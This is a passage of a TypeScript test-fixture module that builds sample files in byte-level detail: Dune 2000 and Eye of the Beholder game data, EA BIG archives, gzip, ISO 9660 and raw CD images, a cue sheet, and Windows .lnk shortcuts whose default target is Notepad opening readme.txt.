    for (let r = 0; r < 8; r++) for (let y = -r; y <= r; y++) for (let x = -r; x <= r; x++) out.push(x * x + y * y <= r * r ? 0 : 0xff);
    return Uint8Array.from(out);
}

/** PALETTE.RES's layout: a table that changes nothing, one halving each index, one reversing them. */
export function dune2000ShadingTables(): Uint8Array {
    return bytes(
        Array.from({ length: 256 }, (_, i) => i),
        Array.from({ length: 256 }, (_, i) => i >> 1),
        Array.from({ length: 256 }, (_, i) => 255 - i)
    );
}

/** FONTCOL.FPL: see-through, a black outline, then 14 reds; the rest black. Blue, green, red and an unused byte each. */
export function dune2000FontPalette(): Uint8Array {
    const out = new Uint8Array(1024);
    for (let i = 2; i < 16; i++) out.set([0, 0, 80 + i * 12, 0], i * 4);
    return out;
}

/** COLOURS.UIB: three named colors as 0x00RRGGBB. */
export function dune2000UiColors(
    colors: [string, number][] = [
        ['Transparent', 0],
        ['Red', 0x5a0010],
        ['Yellow', 0xffff00],
    ]
): Uint8Array {
    return bytes(u32(colors.length), ...colors.map(([name, rgb]) => [...d2kString(name), ...u32(rgb)]));
}

/** MENUS.UIB: two menus, each its name, its layout file and two numbers. */
export function dune2000Menus(): Uint8Array {
    return bytes(u32(2), [...d2kString('MAINMENU'), ...d2kString('mainmenu.uid'), ...u32(0), ...u32(1)], [...d2kString('HELP'), ...d2kString('help.uid'), ...u32(3), ...u32(3)]);
}

/** CAMPAIGN.UIB: 3 houses × 10 records of 260 bytes; the Atreides' first mission two territories, a1v1 or a1v2. */
export function dune2000Campaign(): Uint8Array {
    const out = new Uint8Array(30 * 260);
    const p = 260;
    out.set([4, 5, ...text('a1v1'), 0, ...text('a1v2'), 0], p);
    out.set(f32(1), p + 0x30);
    out.set(text('ATREGAIN'), p + 0xf4);
    out.set(u32(1), p + 0x100);
    return out;
}

/** A gzip file holding “CHIMERA CHIMERA” (fixed Huffman codes, one back-reference), its name and modification time. */
export function gzipFile(contents = 'CHIMERA CHIMERA'): Uint8Array {
    const raw = text(contents);
    const ops: (number | [number, number])[] = contents === 'CHIMERA CHIMERA' ? [...raw.slice(0, 8), [7, 8]] : raw;
    return bytes([0x1f, 0x8b, 8, 8], u32(1_000_000_000), [0, 3], text('chimera.txt'), [0], fixedDeflate(ops), u32(crc32(Uint8Array.from(raw))), u32(raw.length));
}

// Eye of the Beholder

/** Font v2: 6 × 7 characters, a bit a pixel; every character shares one blank block but E, O and B. */
export function eobFont(): Uint8Array {
    const height = 7;
    const glyphs: Record<string, number[]> = {
        E: [0xf8, 0x80, 0x80, 0xf0, 0x80, 0x80, 0xf8],
        O: [0x70, 0x88, 0x88, 0x88, 0x88, 0x88, 0x70],
        B: [0xf0, 0x88, 0x88, 0xf0, 0x88, 0x88, 0xf0],
    };
    const blank = 0x104;
    const at: Record<string, number> = {};
    Object.keys(glyphs).forEach((c, i) => (at[c] = blank + height * (i + 1)));
    const offsets = Array.from({ length: 128 }, (_, c) => at[String.fromCharCode(c)] ?? blank);
    const body = [...new Array(height).fill(0), ...Object.values(glyphs).flat()];
    // The size of the rest: the offsets, height, width and rows.
    return bytes(u16(0x102 + body.length), offsets.flatMap(u16), [height, 6], body);
}

/** A maze: rock everywhere but a corridor along row 5 from x 2 to 9, a door at its east end and stairs down at its west. */
export function eobMazeWalls(): Uint8Array {
    const walls = new Uint8Array(32 * 32 * 4).fill(1);
    for (let x = 2; x <= 9; x++) walls.fill(0, (5 * 32 + x) * 4, (5 * 32 + x) * 4 + 4);
    // A door cell: closed on its west and east sides.
    walls.set([0, 3, 0, 3], (5 * 32 + 10) * 4);
    // Stairs down on the east face of the rock west of the corridor.
    walls[(5 * 32 + 1) * 4 + 1] = 24;
    // A wall the level's .INF sets up: a lever on the north face of the rock south of (4, 5).
    walls[(6 * 32 + 4) * 4] = 40;
    return walls;
}
export const eobMaze = (): Uint8Array => bytes(u16(32), u16(32), u16(4), eobMazeWalls());

/** Wall tiles: 4 tiles (the first empty), bricks in two shades, through two tables of 16 colors. */
export function eobTiles(): Uint8Array {
    const back = Array.from({ length: 16 }, (_, i) => 16 + i);
    const wall = Array.from({ length: 16 }, (_, i) => 32 + i);
    const tile = (f: (x: number, y: number) => number) => Array.from({ length: 32 }, (_, i) => (f((i % 4) * 2, i >> 2) << 4) | f((i % 4) * 2 + 1, i >> 2));
    const bricks = (x: number, y: number) => (y === 3 || y === 7 || x === (y < 4 ? 0 : 4) ? 1 : 9);
    return bytes(
        u16(4),
        back,
        wall,
        new Array(32).fill(0),
        tile(bricks),
        tile((x, y) => 2 + ((x + y) & 3)),
        tile((x, y) => (x === 7 - y ? 12 : 0))
    );
}

/** The view for those tiles: floor and ceiling of tile 2, one kind of wall made of tile 1. */
export function eobView(): Uint8Array {
    const numbers = [...new Array(330).fill(2), ...Array.from({ length: 431 }, (_, i) => (i % 3 === 2 ? 0x4001 : 1))];
    return bytes(u16(numbers.length), numbers.flatMap(u16));
}

/** Decorations: a lever drawn at the near places (rectangle 0, or its mirrored half), then a plaque, with three rectangles. */
export function eobDecorations(): Uint8Array {
    const decoration = (rects: number[], next: number, flags: number, x: number[], y: number[]) => [...rects, next, flags, ...x.flatMap(u16), ...y.flatMap(u16)];
    const none = new Array(10).fill(0xff);
    return bytes(
        u16(2),
        decoration([0, 1, 2, ...none.slice(3)], 1, 1, [80, 72, 64, 0, 0, 0, 0, 0, 0, 0], [40, 44, 48, 0, 0, 0, 0, 0, 0, 0]),
        decoration([0xff, 2, ...none.slice(2)], 0, 0, [0, 60, 0, 0, 0, 0, 0, 0, 0, 0], [0, 30, 0, 0, 0, 0, 0, 0, 0, 0]),
        u16(3),
        [...[0, 0, 2, 16], ...[2, 0, 1, 12], ...[4, 20, 3, 24]].flatMap(u16)
    );
}

/** An item: names, flags, picture, type, place, cell, next, previous, level, value. */
const eobItem = (unid: number, id: number, flags: number, picture: number, type: number, place: number, cell: number, level: number, value = 0) => [
    unid,
    id,
    flags,
    picture,
    type,
    place,
    ...u16(cell),
    ...u16(0),
    ...u16(0),
    level,
    value & 0xff,
];

/** ITEM.DAT: a sword at the start (nowhere yet), a potion on level 1 and a key in a niche, then their names. */
export function eobItems(): Uint8Array {
    const names = ['Mouse Pointer', '', 'Long Sword', 'Potion', 'Healing Potion', 'Key'];
    return bytes(
        u16(3),
        eobItem(2, 1, 0x40, 31, 1, 0, 0, 0),
        eobItem(3, 4, 0x80, 38, 6, 2, 5 * 32 + 4, 1, 1),
        eobItem(5, 1, 0, 50, 38, 8, 6 * 32 + 4, 1, 2),
        u16(names.length),
        names.flatMap((n) => padded(n, 35))
    );
}

/** ITEMTYPE.DAT: an axe, a potion and a ring. */
export function eobItemTypes(): Uint8Array {
    const type = (slots: number, hands: number, ac: number, classes: number, needs: number, small: number[], large: number[], extra = 0) => [
        ...u16(slots),
        ...u16(hands),
        ac & 0xff,
        classes,
        needs,
        ...small,
        ...large,
        0,
        ...u16(extra),
    ];
    return bytes(u16(3), type(0x08, 0x08, 0, 0x09, 1, [1, 6, 0], [1, 4, 0]), type(0x08, 0, 0, 0x0f, 0, [0, 0, 0], [0, 0, 0]), type(0x100, 0, 1, 0x0f, 0, [0, 0, 0], [0, 0, 0], 1));
}

/** A level (.INF, unpacked): its files, doors, timers, two monsters, its walls and decorations (a lever, and the gap it opens), a short script and two cells that run it. */
export function eobLevel(): Uint8Array {
    const name = (s: string) => padded(s, 12);
    const monster = (slot: number, cell: number, facing: number, type: number) => [slot, 0, ...u16(cell), 4, facing, type, 0, 0, 0, ...u16(0), ...u16(slot === 1 ? 2 : 0)];
    const header = [...name('level1.maz'), ...name('brick'), ...name('brick'), 0, 3, 0xff, 0, 0, ...u16(0), ...u16(0), 1, ...name('kobold'), 0xff, ...name('')];
    const timers = [0, 25, 1, 35, 0xff];
    const monsters = [...monster(1, 5 * 32 + 7, 3, 0), ...monster(2, 5 * 32 + 8, 3, 0), ...new Array(28 * 14).fill(0)];
    const commands = [0xec, ...name('brick1.cps'), ...name('brick.dat'), 0xfb, 40, 1, 0, 3, 4, 0xfb, 41, 0, 1, 0, 3];
    // The script: a message (0xF8, the text, then its color), and its end (0xF1); then a second part that only ends.
    const script = [0xf8, ...text('going down...'), 0, 5, 0, 0xf1, 0xf1];
    const before = 2 + header.length + timers.length + monsters.length + 2 + commands.length;
    const triggersAt = before + script.length;
    const trigger = (cell: number, events: number, at: number) => [...u16(cell), events, ...u16(at)];
    return bytes(u16(triggersAt), header, timers, monsters, u16(3), commands, script, u16(2), trigger(5 * 32 + 2, 0x08, before), trigger(6 * 32 + 4, 0x20, before + script.length - 1));
}

/** A level as the game leaves it: the maze packed into 1,200 bytes, then 30 monsters of 28 bytes (one there, one killed). */
function eobLevelState(walls: Uint8Array): number[] {
    const packed = lcwRuns(walls);
    const monster = (cell: number, hp: number) => [0, 0, ...u16(cell), 4, 3, 0, 0, 0, 0, 0, 0, ...u16(8), ...u16(hp & 0xffff), ...u16(cell), ...u16(0), ...u16(0), 0x40, 0x21, 5, 0, 0, 0];
    const empty = [...new Array(23).fill(0), 0x11, 0, 0, 0, 0];
    return [...packed, ...new Array(1200 - packed.length).fill(0), ...monster(5 * 32 + 7, 8), ...monster(0, -3), ...Array.from({ length: 28 }, () => empty).flat()];
}

/** The maze with its door opened (3, closed, to 7, open). */
function eobOpenedWalls(): Uint8Array {
    const walls = eobMazeWalls();
    walls.set([0, 7, 0, 7], (5 * 32 + 10) * 4);
    return walls;
}

/** LEVELS.TMP: level 1 as the party left it (its door open), the other 11 not visited. */
export const eobLevels = (): Uint8Array => bytes(eobLevelState(eobOpenedWalls()), new Array(11 * 2040).fill(0));

/** A saved game: two characters, the party on level 1, an item, level 1 kept, the hand spells' types. */
export function eobSave(): Uint8Array {
    const character = (n: number, name: string, race: number, cls: number, hp: number) => {
        const c = new Array(243).fill(0);
        c.splice(0, 13, n, 1, ...padded(name, 11));
        c.splice(13, 14, ...[18, 18, 50, 50, 10, 10, 12, 12, 14, 14, 16, 16, 9, 9]);
        c.splice(27, 12, hp, hp, 5, 0, race, cls, 0, n, 80, 3, 0, 0);
        c.splice(39, 4, ...u32(5000));
        c.splice(119, 2, ...u16(1));
        return c;
    };
    const items = [...eobItem(2, 1, 0x40, 31, 1, 0, 0, 0), ...eobItem(2, 1, 0x40, 31, 1, 0, 0, 0), ...new Array(498 * 14).fill(0)];
    const types = Array.from({ length: 6 }, () => [...u16(0), ...u16(0), 0, 0x0f, 0, 1, 4, 0, 1, 4, 0, 0, ...u16(0)]).flat();
    return bytes(
        character(0, 'ANYA', 2, 0, 12),
        character(1, 'BRAM', 6, 4, 9),
        ...Array.from({ length: 4 }, () => new Array(243).fill(0)),
        [...u16(1), ...u16(5 * 32 + 3), ...u16(1), ...u16(0), ...u16(1), ...u16(0)],
        new Array(13 * 4).fill(0),
        items,
        eobLevelState(eobOpenedWalls()),
        new Array(11 * 2040).fill(0),
        [0, 0, 0],
        types
    );
}

// EA

/** A BIG archive: its header, a record for each file, the tool's 8-byte mark, then the files, each from a round offset. */
export function bigArchive(signature: 'BIGF' | 'BIG4', files: [string, Uint8Array][], { mark = 'L231', align = 4 }: { mark?: string | null; align?: number } = {}): Uint8Array {
    const records = files.map(([path]) => 8 + path.length + 1);
    const recordsEnd = 16 + records.reduce((a, b) => a + b, 0);
    const headerEnd = recordsEnd + (mark ? 8 : 0);
    const round = (v: number) => Math.ceil(v / align) * align;
    const offsets: number[] = [];
    let at = round(headerEnd);
    for (const [, data] of files) {
        offsets.push(at);
        at = round(at + data.length);
    }
    const size = offsets.length ? offsets.at(-1)! + files.at(-1)![1].length : headerEnd;
    const out = new Uint8Array(size);
    out.set([...text(signature), ...u32(size), ...be32(files.length), ...be32(headerEnd)]);
    let r = 16;
    files.forEach(([path, data], i) => {
        out.set([...be32(offsets[i]), ...be32(data.length), ...text(path), 0], r);
        r += 8 + path.length + 1;
        out.set(data, offsets[i]);
    });
    if (mark) out.set([...text(mark), 0, 0, 0, 0], recordsEnd);
    return out;
}

const iniText = text('; A setting, as Generals writes them\r\nGameData\r\n  ShellMapName = Maps\\ShellMap1\\ShellMap1.map\r\n  ShellMapName = Maps\\ShellMap1\\ShellMap1.map\r\nEnd\r\n');

/** RefPack, as Red Alert 3 packs its files: an INI that repeats itself, packed. */
export const refPackedIni = (): Uint8Array => refPack(Uint8Array.from(iniText));

/** Generals' wrapping of RefPack, as it packs its maps: “EAR”, a NUL, the unpacked size, then the RefPack stream. */
export const earPackedIni = (): Uint8Array => bytes(text('EAR'), [0], u32(iniText.length), refPack(Uint8Array.from(iniText)));

/** Generals' BIG: an INI and a string file, made with the tool that marks “L231”. */
export const bigGenerals = (): Uint8Array =>
    bigArchive('BIGF', [
        ['Data\\INI\\GameData.ini', Uint8Array.from(iniText)],
        ['Data\\English\\Patch.str', Uint8Array.from(text('GUI:Ok\r\n"OK"\r\nEND\r\n'))],
    ]);

/** Red Alert 3's BIG: its INI packed with RefPack, starting at multiples of 64. */
export const bigRedAlert3 = (): Uint8Array => bigArchive('BIG4', [['data\\ini\\gamedata.ini', refPackedIni()]], { mark: 'L280', align: 64 });

// Disc images

/**
 * An ISO 9660 image, 32 sectors: the primary descriptor, El Torito's boot record, Joliet's descriptor and the
 * terminator; each tree's path tables (L and M) and two directories (the root, holding README.TXT and DATA, which holds
 * HELLO.TXT); the boot catalog and a 2 KB boot image; then the two files. Joliet names them “Read me.txt”, “Data”,
 * “Hello.txt”.
 */
export function isoImage(): Uint8Array {
    const SECTOR = 2048;
    const out = new Uint8Array(32 * SECTOR);
    const both16 = (v: number) => [...u16(v), (v >> 8) & 255, v & 255];
    const both32 = (v: number) => [...u32(v), ...be32(v)];
    const put = (sector: number, offset: number, bytes: ArrayLike<number>) => out.set(bytes, sector * SECTOR + offset);
    const padded = (s: string, n: number, fill = 0x20) => [...text(s), ...new Array(n - s.length).fill(fill)];
    const ucs2 = (s: string) => [...s].flatMap((c) => [0, c.charCodeAt(0)]);
    const date7 = [126, 11, 30, 12, 0, 0, 0];
    const date17 = [...text('2026113012000000'), 0];
    const record = (extent: number, size: number, flags: number, name: number[]) => {
        const length = 33 + name.length + (name.length % 2 === 0 ? 1 : 0);
        return [length, 0, ...both32(extent), ...both32(size), ...date7, flags, 0, 0, ...both16(1), name.length, ...name, ...(name.length % 2 === 0 ? [0] : [])];
    };
    const readme = text('This is a disc image Chimera made for its tests.\r\n');
    const hello = text('Hello from the DATA folder.\r\n');
    // Each tree: its directories' sectors, its names, and its path tables'.
    const trees = [
        { root: 24, data: 25, tableL: 20, tableM: 21, names: { readme: text('README.TXT;1'), data: text('DATA'), hello: text('HELLO.TXT;1') } },
        { root: 26, data: 27, tableL: 22, tableM: 23, names: { readme: ucs2('Read me.txt'), data: ucs2('Data'), hello: ucs2('Hello.txt') } },
    ];
    const tableSizes: number[] = [];
    for (const t of trees) {
        put(t.root, 0, [...record(t.root, SECTOR, 2, [0]), ...record(t.root, SECTOR, 2, [1]), ...record(30, readme.length, 0, t.names.readme), ...record(t.data, SECTOR, 2, t.names.data)]);
        put(t.data, 0, [...record(t.data, SECTOR, 2, [0]), ...record(t.root, SECTOR, 2, [1]), ...record(31, hello.length, 0, t.names.hello)]);
        const n = t.names.data.length;
        const entry = (extent: (v: number) => number[], parent: (v: number) => number[]) => [
            1,
            0,
            ...extent(t.root),
            ...parent(1),
            0,
            0,
            n,
            0,
            ...extent(t.data),
            ...parent(1),
            ...t.names.data,
            ...(n % 2 ? [0] : []),
        ];
        const big16 = (v: number) => [(v >> 8) & 255, v & 255];
        put(t.tableL, 0, entry(u32, u16));
        put(t.tableM, 0, entry(be32, big16));
        tableSizes.push(10 + 8 + n + (n % 2));
    }
    const volume = (sector: number, type: number, tree: (typeof trees)[number], tableSize: number, name: number[], escape: number[]) => {
        put(sector, 0, [type, ...text('CD001'), 1, 0, ...padded('CHIMERA', 32)]);
        put(sector, 40, name);
        put(sector, 80, both32(32));
        put(sector, 88, escape);
        put(sector, 120, [...both16(1), ...both16(1), ...both16(SECTOR), ...both32(tableSize), ...u32(tree.tableL), ...u32(0), ...be32(tree.tableM), ...be32(0)]);
        put(sector, 156, record(tree.root, SECTOR, 2, [0]));
        for (const [at, n] of [
            [190, 128],
            [318, 128],
            [446, 128],
            [574, 128],
            [702, 37],
            [739, 37],
            [776, 37],
        ])
            put(sector, at, new Array(n).fill(0x20));
        put(sector, 813, [...date17, ...date17]);
        put(sector, 847, [...text('0000000000000000'), 0, ...text('0000000000000000'), 0]);
        put(sector, 881, [1]);
    };
    volume(16, 1, trees[0], tableSizes[0], padded('CHIMERA_SAMPLE', 32), []);
    put(17, 0, [0, ...text('CD001'), 1, ...padded('EL TORITO SPECIFICATION', 32, 0)]);
    put(17, 0x47, u32(28));
    volume(18, 2, trees[1], tableSizes[1], ucs2('Chimera'.padEnd(16)), text('%/E'));
    put(19, 0, [255, ...text('CD001'), 1]);
    // The boot catalog: a validation entry whose 16 words add up to 0, then the default entry: 4 virtual sectors at 29.
    const validation = [1, 0, 0, 0, ...padded('CHIMERA', 24, 0), 0, 0, 0x55, 0xaa];
    let sum = 0;
    for (let i = 0; i < 32; i += 2) sum = (sum + validation[i] + (validation[i + 1] << 8)) & 0xffff;
    validation.splice(28, 2, ...u16((0x10000 - sum) & 0xffff));
    put(28, 0, [...validation, 0x88, 0, ...u16(0), 0, 0, ...u16(4), ...u32(29)]);
    put(29, 0, [0xfa, 0xf4, ...text(' boot image: CLI, HLT'), ...new Array(486).fill(0), 0x55, 0xaa]);
    put(30, 0, readme);
    put(31, 0, hello);
    return out;
}

/**
 * An ISO 9660 image as Unix programs make one, 25 sectors: Rock Ridge's names, modes and dates (its entries spread over
 * a continuation area for the top folder), a folder, a symbolic link, and a file with an extended attribute record of a
 * sector before its contents.
 */
export function isoRockRidge({ rockRidge = true, xa = false } = {}): Uint8Array {
    const SECTOR = 2048;
    const out = new Uint8Array(25 * SECTOR);
    const both16 = (v: number) => [...u16(v), ...u16be(v)];
    const both32 = (v: number) => [...u32(v), ...be32(v)];
    const put = (sector: number, offset: number, data: ArrayLike<number>) => out.set(data, sector * SECTOR + offset);
    const padded = (s: string, n: number) => text(s.padEnd(n));
    const date7 = [126, 11, 30, 12, 0, 0, -20 & 255];
    const date17 = [...text('2026113012000000'), -20 & 255];
    const entry = (sign: string, data: number[]) => [...text(sign), data.length + 4, 1, ...data];
    const mode = (bits: number, links: number) => entry('PX', [...both32(bits), ...both32(links), ...both32(1000), ...both32(100)]);
    const dates = entry('TF', [0x0e, ...date7, ...date7, ...date7]);
    const name = (s: string) => entry('NM', [0, ...text(s)]);
    // CD-ROM XA's attributes: group 100, owner 1000, everyone may read and run it, in data sectors.
    const xaUse = (folder: boolean) => [...u16be(100), ...u16be(1000), ...u16be(folder ? 0x8d55 : 0x0d55), ...text('XA'), 0, 0, 0, 0, 0, 0];
    const record = (extent: number, size: number, flags: number, id: number[], entries: number[], extended = 0) => {
        const use = [...(xa && entries.length ? xaUse((flags & 2) !== 0) : []), ...(rockRidge ? entries : [])];
        const fixed = 33 + id.length + (id.length % 2 === 0 ? 1 : 0) + use.length;
        const length = fixed + (fixed % 2);
        const bytes = [length, extended, ...both32(extent), ...both32(size), ...date7, flags, 0, 0, ...both16(1), id.length, ...id, ...(id.length % 2 === 0 ? [0] : []), ...use];
        return [...bytes, ...new Array(length - bytes.length).fill(0)];
    };
    const contents = text('Its owner alone can change this.\n');
    const er = entry('ER', [10, 10, 5, 1, ...text('RRIP_1991A'), ...text('ROCK RIDGE'), ...text('P1282')]);
    const [ROOT, MORE, FOLDER, FILE] = [20, 21, 22, 23];
    const [DIR, REG, LNK] = [0o040755, 0o100644, 0o120777];
    // The top folder's own record starts with SP, and goes on in the continuation area, where ER is.
    const top = [...entry('SP', [0xbe, 0xef, xa ? 14 : 0]), ...mode(DIR, 3), ...entry('CE', [...both32(MORE), ...both32(0), ...both32(er.length)])];
    put(ROOT, 0, [
        ...record(ROOT, SECTOR, 2, [0], top),
        ...record(ROOT, SECTOR, 2, [1], mode(DIR, 3)),
        ...record(FOLDER, SECTOR, 2, text('DOCS'), [...mode(DIR, 2), ...dates, ...name('docs')]),
        ...(rockRidge
            ? record(0, 0, 0, text('LATEST.;1'), [...mode(LNK, 1), ...entry('SL', [0, 0, 4, ...text('docs'), 4, 0, 0, 4, ...text('docs'), 0, 10, ...text('A note.txt')]), ...name('latest')])
            : []),
    ]);
    if (rockRidge) put(MORE, 0, er);
    put(FOLDER, 0, [
        ...record(FOLDER, SECTOR, 2, [0], mode(DIR, 2)),
        ...record(ROOT, SECTOR, 2, [1], mode(DIR, 3)),
        ...record(FILE, contents.length, 0x10, text('A_NOTE.TXT;1'), [...mode(REG, 1), ...dates, ...name('A note.txt')], 1),
    ]);
    // The extended attributes: owner 7, group 8, nobody but the owner may read it (the bits are noes, the odd ones always 1).
    put(FILE, 0, [
        ...both16(7),
        ...both16(8),
        ...u16be(0b1111_1111_1010_1010),
        ...date17,
        ...date17,
        ...text('0'.repeat(16)),
        0,
        ...text('0'.repeat(16)),
        0,
        0,
        0,
        ...both16(0),
        ...padded('LINUX', 32),
    ]);
    put(FILE, 180, [1]);
    put(FILE + 1, 0, contents);
    const table = (extent: (v: number) => number[], parent: (v: number) => number[]) => [1, 0, ...extent(ROOT), ...parent(1), 0, 0, 4, 0, ...extent(FOLDER), ...parent(1), ...text('DOCS')];
    put(18, 0, table(u32, u16));
    put(19, 0, table(be32, u16be));
    put(16, 0, [1, ...text('CD001'), 1, 0, ...padded('LINUX', 32), ...padded('ROCK_RIDGE', 32)]);
    put(16, 80, both32(25));
    put(16, 120, [...both16(1), ...both16(1), ...both16(SECTOR), ...both32(22), ...u32(18), ...u32(0), ...be32(19), ...be32(0)]);
    put(16, 156, record(ROOT, SECTOR, 2, [0], []));
    put(16, 190, new Array(623).fill(0x20));
    put(16, 813, [...date17, ...date17, ...text('0'.repeat(16)), 0, ...text('0'.repeat(16)), 0, 1]);
    if (!rockRidge) put(16, 8, [...padded('PLAYSTATION', 32), ...padded('XA_DISC', 32)]);
    if (xa) put(16, 1024, text('CD-XA001'));
    put(17, 0, [255, ...text('CD001'), 1]);
    return out;
}

/** GF(2⁸) by x⁸ + x⁴ + x³ + x² + 1, for a CD's error correction: twice a value, and a third of it. */
const twiceOf = (v: number) => ((v << 1) ^ (v & 0x80 ? 0x11d : 0)) & 0xff;
const THIRDS = (() => {
    const thirds = new Uint8Array(256);
    for (let v = 0; v < 256; v++) thirds[twiceOf(v) ^ v] = v;
    return thirds;
})();

/** One data sector as a CD holds it: ECMA-130's mode 1, or CD-ROM XA's mode 2 with a subheader, in the form it says. */
export function cdSector(address: number, data: Uint8Array, subheader?: [file: number, channel: number, submode: number, coding: number]): Uint8Array {
    const s = new Uint8Array(2352);
    const bcd = (v: number) => (Math.floor(v / 10) << 4) | (v % 10);
    s.fill(0xff, 1, 11);
    s.set([bcd(Math.floor(address / 4500)), bcd(Math.floor(address / 75) % 60), bcd(address % 75), subheader ? 2 : 1], 12);
    const edc = (from: number, to: number) => {
        let crc = 0;
        for (let i = from; i < to; i++) {
            crc ^= s[i];
            for (let bit = 0; bit < 8; bit++) crc = crc & 1 ? (crc >>> 1) ^ 0xd8018001 : crc >>> 1;
        }
        s.set(u32(crc >>> 0), to);
    };
    if (subheader) {
        s.set([...subheader, ...subheader], 16);
        s.set(data, 24);
        if (subheader[2] & 0x20) {
            edc(16, 2348);
            return s;
        }
        edc(16, 2072);
    } else {
        s.set(data, 16);
        edc(0, 2064);
    }
    // P and Q (annex A): each vector's two parity bytes make its sum 0, plain and weighted by powers of 2.
    const header = s.slice(12, 16);
    if (subheader) s.fill(0, 12, 16);
    const parity = (places: number[], first: number, second: number) => {
        let [sum, weighted] = [0, 0];
        for (const p of places) [sum, weighted] = [sum ^ s[p], twiceOf(weighted) ^ s[p]];
        weighted = twiceOf(twiceOf(weighted));
        s[first] = THIRDS[sum ^ weighted];
        s[second] = sum ^ s[first];
    };
    const byte = (word: number, half: number) => 12 + word * 2 + half;
    for (const half of [0, 1])
        for (let c = 0; c < 43; c++)
            parity(
                Array.from({ length: 24 }, (_, m) => byte(43 * m + c, half)),
                byte(1032 + c, half),
                byte(1075 + c, half)
            );
    for (const half of [0, 1])
        for (let d = 0; d < 26; d++)
            parity(
                Array.from({ length: 43 }, (_, m) => byte((44 * m + 43 * d) % 1118, half)),
                byte(1118 + d, half),
                byte(1144 + d, half)
            );
    s.set(header, 12);
    return s;
}

/**
 * A raw CD image: an .iso's sectors as the disc holds them (mode 1, or CD-ROM XA's form 1), then, with `audio`, that
 * many sectors of a 441 Hz tone, as an audio track is. XA's has a sector of form 2 in the system area, as PlayStation's have.
 */
export function rawDisc(iso: Uint8Array, { xa = false, audio = 0 } = {}): Uint8Array {
    const count = iso.length / 2048;
    const out = new Uint8Array((count + audio) * 2352);
    for (let i = 0; i < count; i++) {
        const data = iso.subarray(i * 2048, (i + 1) * 2048);
        out.set(cdSector(150 + i, data, xa ? [0, 0, i === 15 ? 0x20 : 8, 0] : undefined), i * 2352);
    }
    const sound = new DataView(out.buffer, count * 2352);
    for (let i = 0; i < audio * 588; i++) for (const side of [0, 2]) sound.setInt16(i * 4 + side, Math.round(8000 * Math.sin((2 * Math.PI * i) / 100)), true);
    return out;
}

/** A cue sheet for the raw CD image sample: its data track, and its audio one after a gap of 2 sectors. */
export const cueSheet = (): Uint8Array =>
    Uint8Array.from(
        text(
            [
                'REM GENRE Test',
                'TITLE "Chimera sample disc"',
                'FILE "disc-raw.bin" BINARY',
                '  TRACK 01 MODE2/2352',
                '    INDEX 01 00:00:00',
                '  TRACK 02 AUDIO',
                '    TITLE "A4, near enough"',
                '    PERFORMER "A sine wave"',
                '    FLAGS DCP',
                '    INDEX 00 00:00:25',
                '    INDEX 01 00:00:27',
                '',
            ].join('\r\n')
        )
    );

// Windows shortcuts

/** When the shortcut’s folders and file changed: 2009-12-09 10:02:00, as an MS-DOS date and time. */
const CHANGED = [0x89, 0x3b, 0x40, 0x50];
/** A property store of one set: its ID as bytes, then each property's number and value (its type, then its data). */
export function propertySet(id: string, properties: [number, number[]][]): number[] {
    const values = properties.flatMap(([n, value]) => [...u32(value.length + 9), ...u32(n), 0, ...value]);
    return [...u32(values.length + 28), ...text('1SPS'), ...classBytes(id), ...values, ...u32(0)];
}
/** A string in UTF-16, as a property store has it (VT_LPWSTR), padded to 4 bytes. */
export const propertyText = (s: string) => {
    const chars = [...s, '\0'].flatMap((c) => u16(c.charCodeAt(0)));
    return [...u32(0x1f), ...u32(s.length + 1), ...chars, ...new Array(chars.length % 4).fill(0)];
};
/** The sample's extra blocks: the target in System32 (a known folder: the rest of the path starts at the last step), and the app's ID. */
export const SHORTCUT_BLOCKS: [number, number[]][] = [
    [0xa000000b, [...classBytes('{1AC14E77-02E7-4E5D-B744-2EB1AE5198B7}'), ...u32(0xd7)]],
    [0xa0000009, [...propertySet('{9F4C2855-9F79-4B39-A8D0-E1D42DE1D5F3}', [[5, propertyText('Chimera.Sample')]]), ...u32(0)]],
];

/**
 * A Windows shortcut (.lnk) to a file under C:\, as Explorer writes one: the header, the target's ID list (This PC, the
 * drive, each folder, the file), the link info (a fixed drive and the full path), Unicode strings, and a tracker block
 * naming the machine (chimera-pc) with an object ID made from a network card (00:11:22:33:44:55). By default, Notepad
 * opening readme.txt; the options make the shortcuts malware sends.
 */
export function windowsShortcut({
    path = 'C:\\Windows\\System32\\notepad.exe',
    args = 'readme.txt',
    icon = 'C:\\Windows\\System32\\notepad.exe',
    description = 'Read me',
    show = 1,
    old = false,
    share = '',
    blocks = [],
}: {
    path?: string;
    args?: string;
    icon?: string;
    description?: string;
    show?: number;
    /** As Windows 95 makes one: 8-bit strings, items without extension blocks, nothing after the strings. */
    old?: boolean;
    /** On this network share, not a drive. */
    share?: string;
    /** More extra data blocks: their signature and data. */
    blocks?: [number, number[]][];
} = {}): Uint8Array {
    const utf16 = (s: string) => [...s].flatMap((c) => u16(c.charCodeAt(0)));
    const ansi = (s: string) => [...text(s), 0];
    const [drive, ...parts] = path.split('\\');
    // The shell items: This PC (a root folder), the drive, then each folder and the file, by their names.
    const item = (body: number[]) => [...u16(body.length + 2), ...body];
    const items = [
        item([0x1f, 0x50, 0xe0, 0x4f, 0xd0, 0x20, 0xea, 0x3a, 0x69, 0x10, 0xa2, 0xd8, 0x08, 0x00, 0x2b, 0x30, 0x30, 0x9d]),
        item([0x2f, ...ansi(`${drive}\\`), ...new Array(20 - drive.length).fill(0)]),
        ...parts.map((name, i) => {
            const folder = i < parts.length - 1;
            const short = old ? name : `${name.replace(/\..*/, '').slice(0, 6).toUpperCase()}~1`;
            const own = [folder ? 0x31 : 0x32, 0, ...u32(folder ? 0 : 193_536), ...CHANGED, ...u16(folder ? 0x10 : 0x20), ...ansi(short)];
            if (old) return item([...own, 0]);
            if (own.length % 2) own.push(0);
            // Windows 7's extension block (0xBEEF0004, version 8): made and opened, the file's record on the disk, the long name.
            const long = [...utf16(name), 0, 0];
            const block = [
                ...u16(8),
                ...u32(0xbeef0004),
                ...CHANGED,
                ...CHANGED,
                ...u16(42),
                ...u16(0),
                ...u32(1234 + i),
                ...u16(0),
                ...u16(3),
                ...u32(0),
                ...u32(0),
                ...u16(0),
                ...u32(0),
                ...long,
                ...u16(own.length + 2),
            ];
            return item([...own, ...u16(block.length + 2), ...block]);
        }),
    ];
    const idList = [...u16(items.reduce((n, i) => n + i.length, 0) + 2), ...items.flat(), 0, 0];
    // The link info: its header (0x1C), the volume ID (a fixed drive, serial 1234ABCD, no label), the path, the suffix.
    const volume = [...u32(17), ...u32(3), ...u32(0x1234abcd), ...u32(16), 0];
    const base = ansi(path);
    const infoSize = 28 + volume.length + base.length + 1;
